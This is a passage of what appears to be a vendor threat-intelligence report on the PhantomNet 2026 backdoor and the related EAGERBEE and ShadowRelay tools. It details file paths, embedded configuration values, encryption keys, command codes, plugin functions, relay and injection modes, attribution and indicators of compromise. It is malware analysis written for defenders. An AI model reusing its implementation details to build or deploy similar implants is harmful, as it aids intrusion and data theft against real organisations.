| %PUBLIC%\\Libraries\\clrver.exe | File contents unknown |
| %PUBLIC%\\Libraries\\mscoree.cab | HideNet shellcode (file contents unknown) |
| %PUBLIC%\\Libraries\\\*.ext | Encrypted PhantomNet plugins. A separate thread monitors for their appearance, then decrypts and runs them |
| %PUBLIC%\\Libraries\\auto.au3 | AutoIt loader for the data.dat shellcode that launches PhantomNet |
| %PUBLIC%\\Libraries\\AutoIt3.exe | Legitimate AutoIt interpreter |
| %PUBLIC%\\Libraries\\cf\_%08x.dat | Encrypted active PhantomNet configuration |
| %PUBLIC%\\Libraries\\cache.dat | Encrypted HideNet configuration: IP:PORT entries and the Cascade port – see the relevant section for details |
| C:\\ProgramData\\SysConfig.dat | XOR-encrypted persistence parameters |

The table above lists the paths used by the PhantomNet backdoor once it is installed on the system. Initially, the attackers place these files in a different directory of their choice and use the AutoIt interpreter to run the auto.au3 script. The script decrypts and runs the shellcode from data.dat. The shellcode is encrypted with AES-256-CBC, and the key is the SHA256 hash of the last 16 bytes of the `data.dat` file. Microsoft CryptoAPI functions handle the AES key derivation and decryption.

After PhantomNet first runs, the backdoor sets up persistence through a previously undocumented loader, `%PUBLIC%\Libraries\mscoree.dll`, which we named WasmLoader, and relies on it exclusively from then on. This means the AutoIt interpreter and the shellcode loader are only used the very first time the backdoor runs. PhantomNet then copies `data.dat, mscoree.dll, clrver.exe, mscoree.cab, and the *.ext` files to the `%PUBLIC%\Libraries directory`.

Like earlier versions, PhantomNet contains an embedded configuration stored in plaintext. Since the structure has no field names, we used our own labels in the table below to make the analysis easier to follow:

|     |     |     |
| --- | --- | --- |
| **Configuration field** | **Value** | **Description** |
| host1 | 45.89.229\[.\]19 | C2 server IP address |
| port1 | 80  | C2 server port |
| password | 3edc#EDC | Initial password for deriving the AES-256-CBC encryption key (a SHA256 hash of the password computed with Microsoft CryptoAPI); this key encrypts data before it is sent over WebSocket |
| reconnect_interval, s | 60  | Reconnection interval after a session drops |
| heartbeat_interval, s | 10  | Sets the heartbeat packet interval |
| work_hour_start | 0   | Working hours |
| work_hour_end | 0   |
| work_dayofweek_start | 0   | Working days |
| work_dayofweek_end | 0   |
| persistence_type | 1   | Persistence type: 1 means registered as a service |
| establish_persistence | 1   | Determines whether to establish persistence on the system |
| integrity_level | 0   | Privilege level for persistence (for example, this determines whether the HKCU or HKLM registry hive is used) |
| update_config | 0   | Flag to update the C2 address before launch – see the “C2 address updates” section for details |
| dword_hidenetwork | 0   | Enables HideNet mode – see the section of the same name below for details |
| cascade_listen_port | 0   | Enables Cascade mode – see the section of the same name below for details |

Once launched, PhantomNet tries to read an external configuration from `%PUBLIC%\Libraries\cf_<8-byte ID>.dat`. The 8-byte identifier in the file name is either the CRC32 of the `data.dat` contents (if the file exists) or the `String.hashCode()` hash of the full path to `data.dat`. The configuration itself is decrypted with the same XOR algorithm as in WasmLoader.

The implant supports up to five C2 servers (it connects to the first available one, optionally through SOCKS), a flexible operating schedule (configurable intervals by day and hour), and C2 updates from a URL. The persistence type is set by the `persistence_type` value. All the chains described above used type 1 (a service) with the following default values:

-   Name: `ScNetSvc`
-   File path: `C:\Windows\system32\svchost.exe -k netsvcs`
-   Display name: `Network Services Manager`

The persistence settings are stored in `%ALLUSERSPROFILE%\SysConfig.dat`, XOR-encrypted with the key `7A 3F 92 5E C1 4F D5 2B`.

The backdoor then enters an infinite loop of communication with the C2 server. It checks the callback schedule (days of the week and time window). If the conditions are met, it starts two threads: the main one and a watchdog that reads the external configuration every 3 seconds.

The main thread connects to the first available C2 server out of up to five (optionally through SOCKS), switches to the WebSocket protocol, and encrypts the traffic on top of that with AES-256-CBC. The key is derived from the password field in the configuration through Microsoft CryptoAPI.

During an active session with the C2 server, the backdoor runs the following threads:

-   File plugin installation
-   Command processing
-   Sending heartbeat packets
-   Cascade mode (if enabled in the configuration)
-   Injection of HideNet shellcode into the `cmd.exe` and `powershell.exe` processes (if enabled in the configuration)

### WasmLoader

WasmLoader is a DLL named `mscoree.dll` written in C. Its main purpose is to load and execute shellcode containing WebAssembly bytecode by using the open-source library [Wasm3](https://github.com/wasm3/wasm3/tree/main).

Before loading the shellcode, the malware saves its own path to the `%ALLUSERSPROFILE%\path` file. However, before writing that, the malware encrypts the path string with the following algorithm:

```
encrypted_byte = ~(byte ^ 0x4B)
```

Note that the path is saved only if the path to the file that loaded `mscoree.dll` does not contain the string `DeviceSync`.

WasmLoader then reads the shellcode from data.dat stored in the same directory as the loader. This shellcode is then processed with the Wasm3 library. First, the loader creates WebAssembly bindings for five native functions so the main shellcode can call them by name at runtime. These functions are listed below.

-   alloc_exec_memory
-   write_shellcode
-   execute_shellcode
-   set_shellcode
-   decrypt_aes256

Once the functions are bound, the loader executes a function named `run_with_decrypted_shellcode`, which is implemented in the main shellcode.

### PhantomNet commands

PhantomNet supports nine commands.

|     |     |     |     |
| --- | --- | --- | --- |
| **PhantomNet 2026**  <br>**Control codes** | **Description** | **Core Module 2020** | **PhantomNet 2024** |
| 0x547cba78 | Set and send the session key |     | ✔   |
| 0x110010 | Send a heartbeat packet | ✔   | ✔   |
| 0x110020 | Start PhantomNet |     |     |
| 0x110030 | End the current session |     |     |
| 0x110040 | Pass commands to the plugin manager (see below for details) | ✔   | ✔   |
| 0x110070 | Set a speed limit (speed_limit) for unused TCP data-sending functions |     |     |
| 0x110080 | Shut down PhantomNet |     |     |
| 0x1100A0 | Get the Cascade UplinkPort (listening port) |     |     |
| 0x1100A2 | Start Cascade mode on the specified port and save the active PhantomNet configuration to the file system |     |     |

Some commands in the 2026 version of PhantomNet have retained the same codes and functionality as in the 2020 and 2024 versions.

### Plugin manager commands

Plugin management instructions are passed inside the command with code 0x110040.

|     |     |     |     |
| --- | --- | --- | --- |
| **PhantomNet 2026**  <br>**plugin_cmd** | **Description** | **Core Module 2020** | **PhantomNet 2024** |
| 0   | Install the plugin by code | Check plugin status |     |
| 1   | Create and initialize a plugin instance | ✔   | ✔   |
| 2   | Install the DLL plugin | ✔   | ✔   |
| 4   | Stop the plugin instance | ✔   | ✔   |
| 5   | Pass the command to the plugin | ✔   | ✔   |
| 0xF | Get information about installed plugins |     |     |
| 0x10 | Unload the plugin by code |     |     |

The plugin manager command set in PhantomNet 2026 is almost identical to previous releases, with only minor additions.

### New PhantomNet features

This section covers all the new features and major changes in PhantomNet 2026.

### Renamed exported functions in plugins

Since 2017, PhantomNet plugins had used the same names of exported functions, with one of them containing a typo: GetPluginInfomation (the “r” in “Information” is missing). For unknown reasons, the developers renamed all four functions in the 2026 version:

|     |     |
| --- | --- |
| **Names of exported functions in PhantomNet plugins** |     |
| **Since 2017** | **2026 version** |
| GetPluginInfomation | RetrievePluginDetails |
| GetRegisterCode | ObtainPluginCode |
| GetPluginObject | CreatePluginInstance |
| DeletePluginObject | DestroyPluginInstance |

In the PhantomNet 2026 backdoor itself, these names don’t appear as plaintext strings. Instead, they are assembled from parts:

[![Usage of exported functions across PhantomNet versions](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/91e3f2044ca2ea96.png "eagerbee-phantomnet13")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02171714/eagerbee-phantomnet13.png)

Usage of exported functions across PhantomNet versions

### Cascade mode

Cascade is the name that the backdoor’s developers use for the new operating mode of PhantomNet.

[![Strings referencing Cascade mode in PhantomNet 2026](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/38c4f84c97606f09.png "eagerbee-phantomnet14")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02171741/eagerbee-phantomnet14.png)

Strings referencing Cascade mode in PhantomNet 2026

This mode relays traffic between the C2 server and other compromised systems. When the mode is active, the backdoor opens an attacker-specified port for incoming connections. For each client that connects, it sets up a separate connection to the C2 server and passes data between the two. This turns the PhantomNet-infected system into an intermediate node that lets other compromised devices communicate with the C2 server when they cannot connect to it directly. We have not yet observed this mode in the wild.

### HideNet mode

The PhantomNet 2026 configuration can also enable HideNet mode – this name also comes from the malware code.

[![Strings referencing HideNet mode in PhantomNet 2026](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/00321ad1e1979a84.png "eagerbee-phantomnet15")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02171806/eagerbee-phantomnet15.png)

Strings referencing HideNet mode in PhantomNet 2026

At the time of publication, its capabilities have not been fully analyzed, as we have not yet obtained the shellcode that contains this mode’s core logic.  
However, we found that when HideNet mode is active, the backdoor creates a separate thread that injects shellcode into the cmd.exe and powershell.exe processes. PhantomNet also keeps the HideNet configuration up to date by periodically refreshing the IP:port pairs of active C2 servers, as well as the port used by Cascade mode. We have not yet observed this mechanism in the wild either.

### C2 address updates

The PhantomNet 2026 configuration includes a mode for updating the C2 server address. When this mode is enabled, the implant uses WinHTTP to download a page from a specified URL and get new C2 parameters: host, port, and password. The implant searches the page for a specified marker string that indicates the start of the encrypted data and extracts the fragment between the first and last colons. This fragment is Base64-encoded ciphertext. The backdoor then decodes the AES-256-ECB key, which is stored in Base64 format in the embedded configuration, uses it to decrypt the ciphertext, and gets a string in the format host|port|password. It then updates the active configuration with these values and reconnects to the new C2.

### PhantomNet plugins

In the incidents described above, we saw two plugins in use: ExplorerManager and RemoteShell. We also found a reference to a ScreenSpy plugin in the PhantomNet code itself, though we have not yet observed this plugin in the wild.

[![Reference to a ScreenSpy plugin in PhantomNet 2026 code](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4456f2fb320d1209.png "eagerbee-phantomnet16")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02171842/eagerbee-phantomnet16.png)

Reference to a ScreenSpy plugin in PhantomNet 2026 code

After each plugin is reflectively loaded into memory, the backdoor obfuscates all bytes of its DOS header up to the PE header.

#### ExplorerManager

ExplorerManager is a file manager and data upload/download module built around a `std::deque` command queue.  
The plugin can:

-   Collect information about logical drives and list directory contents with metadata
-   Spoof file timestamps
-   Search for, rename, copy, move and delete files
-   Run files through `CreateProcessW` with a hidden window or through Task Scheduler with a one-time task named `TempExec_YYYYMMDD_HHMMSS_mmmm` that is deleted after 10 seconds

To exfiltrate data, the plugin can use up to three parallel threads that pick up tasks from a global queue and send files to the C2 in 50 KB chunks, with optional rate limiting.  
The plugin’s name, code and module name almost exactly match those of the ExplorerManager plugin from the 2020 Core Module backdoor, as well as the description of the DOWNTOWN backdoor (PhantomNet, SManager) in the [2023 Elastic report](https://www.elastic.co/security-labs/threat-command/introducing-the-ref5961-intrusion-set).

|     |     |     |
| --- | --- | --- |
|     | **ExplorerManager in PhantomNet 2026** | **ExplorerManager in Core Module 2020** |
| Module name | ExplorerManagerS.dll | ExplorerManagerC.dll |
| Plugin code | 0x1020304 |     |

The plugin’s main command codes have not changed, but the set of subcommands has been expanded.

|     |     |
| --- | --- |
| **Command** | **Subcommands** |
| 0x101 | 0xFE010301, 0xFE010302, 0xFE010315 |
| 0x102 | 0xFF010301, 0xFF010302, 0xFF010303 |
| 0x103 | 0xFF010201, 0xFF010202, 0xFF010203, 0xFF010204, 0xFF010207, 0xFE010317 |
| 0x104 | 0xFE010303, 0xFE010304, 0xFE010305, 0xFE010306, 0xFE010307, 0xFE010308, 0xFE01030A, 0xFE010310 |

#### RemoteShell

RemoteShell is a remote command shell plugin that received far more new features than ExplorerManager.

First, it now has a standalone built-in interpreter that supports 22 built-in commands: cd, dir, type, copy, del, mkdir, rmdir, echo, set, env, pwd, whoami, hostname, ver, date, time, help, cls, tasklist, netstat, ipconfig, and net user.

All of them are implemented through WinAPI calls and don’t rely on any external executables.

Second, the interactive shell is now built on the open-source winpty project: RemoteShell drops an embedded legitimate winpty-agent.exe into %ALLUSERSPROFILE% folder on infected host, where it receives commands from the plugin and passes them to the cmd.exe process through named pipes.  
Commands

|     |     |
| --- | --- |
| **Command** | **Logic** |
| 1   | Run the command through the built-in interpreter or offer to launch the interactive shell |
| 4   | Launch the shell: copy winpty-agent.exe, run it, and create a command-processing thread |
| 5   | Stop the shell |
| 6   | Reconnaissance commands: send the following commands to the shell: systeminfo, net user, and ipconfig /all |
| 7   | Send Ctrl+C to the shell |
| 9   | Launch the interactive shell and run the queued command |

## Victims

**Attacks involving EAGERBEE and ShadowRelay  
**

While investigating this activity, we identified dozens of affected organizations in Russia and Belarus. The attacks hit a wide range of sectors: government, education and science, large enterprises, and small and medium-sized businesses. In other words, the attackers did not limit themselves to organizations of any particular type or size.

**Attacks involving PhantomNet 2026  
**

Unlike the EAGERBEE and ShadowRelay campaigns, attacks with the new PhantomNet version were limited to Russia alone and were noticeably smaller in scale – fewer than ten affected organizations. The targeting is clearly sector-specific: every identified target is either a government agency or organization, or belongs to the science and education sector.

## Attribution

This research is the first to demonstrate a direct link between ShadowRelay, two other backdoors (EAGERBEE and PhantomNet), and the HelloNet campaign:

-   The attackers used ShadowRelay to deploy EAGERBEE on the system.
-   ShadowRelay connected to the same C2 server that was used around the same time in the HelloNet campaign to access the compromised infrastructure.

We also observed EAGERBEE and ShadowRelay used together on dozens of hosts in Russia and Belarus. The new version of the PhantomNet backdoor, however, was first detected only in the HelloNet campaign – and once it was launched, the attackers again deployed the EAGERBEE and ShadowRelay pair.

The diagram below summarizes the links we identified between the tools in the attack chains described above, along with their possible attribution to specific groups.

[![Links between tools, groups, and campaigns](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bf5e5443e8cc9700.png "eagerbee-phantomnet17")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/02172107/eagerbee-phantomnet17.png)

Links between tools, groups, and campaigns

EAGERBEE and PhantomNet have previously been linked to the activity of several Chinese-speaking groups and threat clusters, including [REF5961](https://www.elastic.co/security-labs/threat-command/introducing-the-ref5961-intrusion-set), LuckyMouse, IronHusky (TA428), and [CactusPete (Tonto Team)](https://www.lac.co.jp/lacwatch/report/20250514_004379.html). In 2024, [Sophos](https://www.sophos.com/it-it/blog/operation-crimson-palace-sophos-threat-hunting-unveils-multiple-clusters-of-chinese-state-sponsored-activity-targeting-southeast-asia) researchers discovered both backdoors during Operation Crimson Palace and identified a separate activity cluster, Cluster Alpha (STAC1248), noting its overlaps with the tools and tactics of known groups. However, in May 2025, [ESET](https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2024-q1-2025/) researchers revised the attribution of several previously described campaigns (including REF5961 and Cluster Alpha), linking them to the Worok group with medium confidence.

We attribute the use of the ShadowRelay, EAGERBEE, and PhantomNet toolset to the CoughingDown group’s activity. It is still unclear whether CoughingDown ran the HelloNet campaign on its own, or whether another group executed the initial breach and then handed over access to the compromised networks. At the same time, [Positive Technologies](https://positechglobal.com/en/research/analytics/results-of-incident-investigation-and-compromise-assessment-projects-2025-2026/) researchers linked attacks through ViPNet infrastructure that involved EAGERBEE (Donnect) and ShadowRelay to the IAmTheKing (Obstinate Mogwai) group. In addition, [Solar 4RAYS](https://rt-solar.ru/solar-4rays/blog/5487/) researchers previously attributed the 2021–2022 attacks on ViPNet infrastructure to the IronHusky (TA428) and BlueTraveller (TaskMasters) groups. Given these overlaps, we cannot rule out the possibility that several Chinese-speaking groups coordinated their actions in the HelloNet campaign.

## Conclusion

Our research uncovered an updated version of the PhantomNet backdoor, along with new plugins and loaders for PhantomNet, EAGERBEE, and ShadowRelay, revealing previously unknown operational links between these tools. We also found direct overlaps with the HelloNet campaign. We link the use of these three implants to the activity of the Chinese-speaking group CoughingDown.

EAGERBEE and ShadowRelay were most often used together in attacks on organizations in Russia and Belarus, while the new version of PhantomNet appeared only in isolated episodes of the HelloNet campaign. We may be seeing an early stage in the use of this variant, and attacks involving it could become more widespread. The history of EAGERBEE in Russia deserves special attention: research shows the backdoor has been used there since at least April 2022, which predates the first publicly known cases of its deployment outside Russia. The Russian variant differs from those observed elsewhere in both its code and set of plugins, suggesting parallel development.

One of the key outcomes of this research was reconstructing the order in which the tools were deployed. We found that ShadowRelay was used to install EAGERBEE, and that in some HelloNet episodes, the EAGERBEE and ShadowRelay pair appeared on compromised systems after PhantomNet had been used. This allowed us to establish a direct link between tools that other researchers had previously reported finding together.

That said, the overlaps with CoughingDown apply only to certain HelloNet episodes and are insufficient to extend this attribution to the entire campaign. PhantomNet was present only in some cases, and other HelloNet tools show no convincing technical links to EAGERBEE, ShadowRelay, or PhantomNet.

## Indicators of compromise

*\* Additional indicators of compromise and YARA detection rules are available to customers of the Kaspersky APT Intelligence Reporting service. Contact* [*intelreports@kaspersky.com*](mailto:intelreports@kaspersky.com) *for more details.*

### File

EAGERBEE backdoor  
[CED9A1D9F49704D4FBC9A3B03D8610A1](https://opentip.kaspersky.com/CED9A1D9F49704D4FBC9A3B03D8610A1/results/?icid=gl_sl_post-opentip_sm-team_1b1c2d66427b3aa4&utm_source=SL&utm_medium=SL&utm_campaign=SL)

C:\\Windows\\System32\\imsman.dll  
[D7078D00009D85CC42AA367635D4DDC4](https://opentip.kaspersky.com/D7078D00009D85CC42AA367635D4DDC4/results/?icid=gl_sl_post-opentip_sm-team_4c3045d6b3dc237a&utm_source=SL&utm_medium=SL&utm_campaign=SL) C:\\Windows\\System32\\zomnet.dll  
[43F77C670BD24663463F169A533D749C](https://opentip.kaspersky.com/43F77C670BD24663463F169A533D749C/results/?icid=gl_sl_post-opentip_sm-team_ab2be5cb13de213d&utm_source=SL&utm_medium=SL&utm_campaign=SL) C:\\Windows\\System32\\ntmsvers.dll

ShadowRelay loader  
[A73F0FA21E7F895D6182AAA0290D889E](https://opentip.kaspersky.com/A73F0FA21E7F895D6182AAA0290D889E/results/?icid=gl_sl_post-opentip_sm-team_ba4b380346a8e4ee&utm_source=SL&utm_medium=SL&utm_campaign=SL)

ShadowRelay backdoor  
[9466AA6A33EE07D0B3CB4189D439A3CA](https://opentip.kaspersky.com/9466AA6A33EE07D0B3CB4189D439A3CA/results/?icid=gl_sl_post-opentip_sm-team_4e2a4c8e9a589301&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
C:\\ProgramData\\Microsoft\\Search\\EventMg.exe  
[E2A4FA22E28B65AA5ABCAF6DDCB10623](https://opentip.kaspersky.com/E2A4FA22E28B65AA5ABCAF6DDCB10623/results/?icid=gl_sl_post-opentip_sm-team_8c5a98e4a7f88cac&utm_source=SL&utm_medium=SL&utm_campaign=SL) C:\\Program Files\\Sobol\\SblUpdate64.exe  
[3FC2E5595DB5FD940064055400BA0B89](https://opentip.kaspersky.com/3FC2E5595DB5FD940064055400BA0B89/results/?icid=gl_sl_post-opentip_sm-team_5baabae8551b4cfe&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[24425B8093A62F0DD6146433C1512DA8](https://opentip.kaspersky.com/24425B8093A62F0DD6146433C1512DA8/results/?icid=gl_sl_post-opentip_sm-team_4aaecf37d9b522a9&utm_source=SL&utm_medium=SL&utm_campaign=SL)

HelloBackdoor  
[1BFE2B9493128574907A8279256A8BCC](https://opentip.kaspersky.com/1BFE2B9493128574907A8279256A8BCC/results/?icid=gl_sl_post-opentip_sm-team_d86287b0e61439bd&utm_source=SL&utm_medium=SL&utm_campaign=SL) C:\\Program Files (x86)\\InfoTeCS\\ViPNet CSP\\Rngsdkcfg.Exe

WasmLoader  
[49D010BCE681DF8D560184E5AAA3CFE2](https://opentip.kaspersky.com/49D010BCE681DF8D560184E5AAA3CFE2/results/?icid=gl_sl_post-opentip_sm-team_271c1537dd13a6dc&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[8EBEF026EDB03188C032074521584F67](https://opentip.kaspersky.com/8EBEF026EDB03188C032074521584F67/results/?icid=gl_sl_post-opentip_sm-team_c38f6dd959c3aee5&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[A435B2A7B224FA96A614A12350200D59](https://opentip.kaspersky.com/A435B2A7B224FA96A614A12350200D59/results/?icid=gl_sl_post-opentip_sm-team_c8e9704f777399c0&utm_source=SL&utm_medium=SL&utm_campaign=SL)

Typhoon Loader  
[6A63D036581E091260E959F2821A7BAF](https://opentip.kaspersky.com/6A63D036581E091260E959F2821A7BAF/results/?icid=gl_sl_post-opentip_sm-team_e2072ac997cb7594&utm_source=SL&utm_medium=SL&utm_campaign=SL) C:\\Windows\\System32\\tsvipsrv.dll

Tool for adding exclusions to ViPNet Application Control  
[6001829A128FE264B4403138700C11A8](https://opentip.kaspersky.com/6001829A128FE264B4403138700C11A8/results/?icid=gl_sl_post-opentip_sm-team_98dbac2b800b8c6f&utm_source=SL&utm_medium=SL&utm_campaign=SL) C:\\Windows\\puh.exe

### Network

Typhoon Loader C2  
[176.32.39\[.\]195](https://opentip.kaspersky.com/176.32.39.195/results/?icid=gl_sl_post-opentip_sm-team_8c785c2060296e30&utm_source=SL&utm_medium=SL&utm_campaign=SL)

EAGERBEE C2  
[82.25.35\[.\]104](https://opentip.kaspersky.com/82.25.35.104/results/?icid=gl_sl_post-opentip_sm-team_482a01e4500c2e01&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[top.argshipgis\[.\]com](https://opentip.kaspersky.com/top.argshipgis.com/results/?icid=gl_sl_post-opentip_sm-team_01c84a17821afbe1&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[top.glongtim\[.\]com](https://opentip.kaspersky.com/top.glongtim.com/results/?icid=gl_sl_post-opentip_sm-team_b6b1e3d8f80ea3d6&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[seat.glongtim\[.\]com](https://opentip.kaspersky.com/seat.glongtim.com/results/?icid=gl_sl_post-opentip_sm-team_60194a52a2b479bf&utm_source=SL&utm_medium=SL&utm_campaign=SL)

PhantomNet C2  
[45.89.229\[.\]19](https://opentip.kaspersky.com/45.89.229.19/results/?icid=gl_sl_post-opentip_sm-team_eb3263c661d0c822&utm_source=SL&utm_medium=SL&utm_campaign=SL)

ShadowRelay C2  
[5.39.253\[.\]206](https://securelist.com/eagerbee-phantomnet-2026-backdoors-hellonet/122145/&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[38.180.38\[.\]218](https://opentip.kaspersky.com/38.180.38.218/results/?icid=gl_sl_post-opentip_sm-team_468bc9e40b9509be&utm_source=SL&utm_medium=SL&utm_campaign=SL)

Plink SSH Servers  
[5.39.253\[.\]206](https://opentip.kaspersky.com/5.39.253.206/results/?icid=gl_sl_post-opentip_sm-team_cc66f5984ec051d8&utm_source=SL&utm_medium=SL&utm_campaign=SL)  
[107.148.37\[.\]48](https://opentip.kaspersky.com/107.148.37.48/results/?icid=gl_sl_post-opentip_sm-team_9ca272e33e866525&utm_source=SL&utm_medium=SL&utm_campaign=SL)
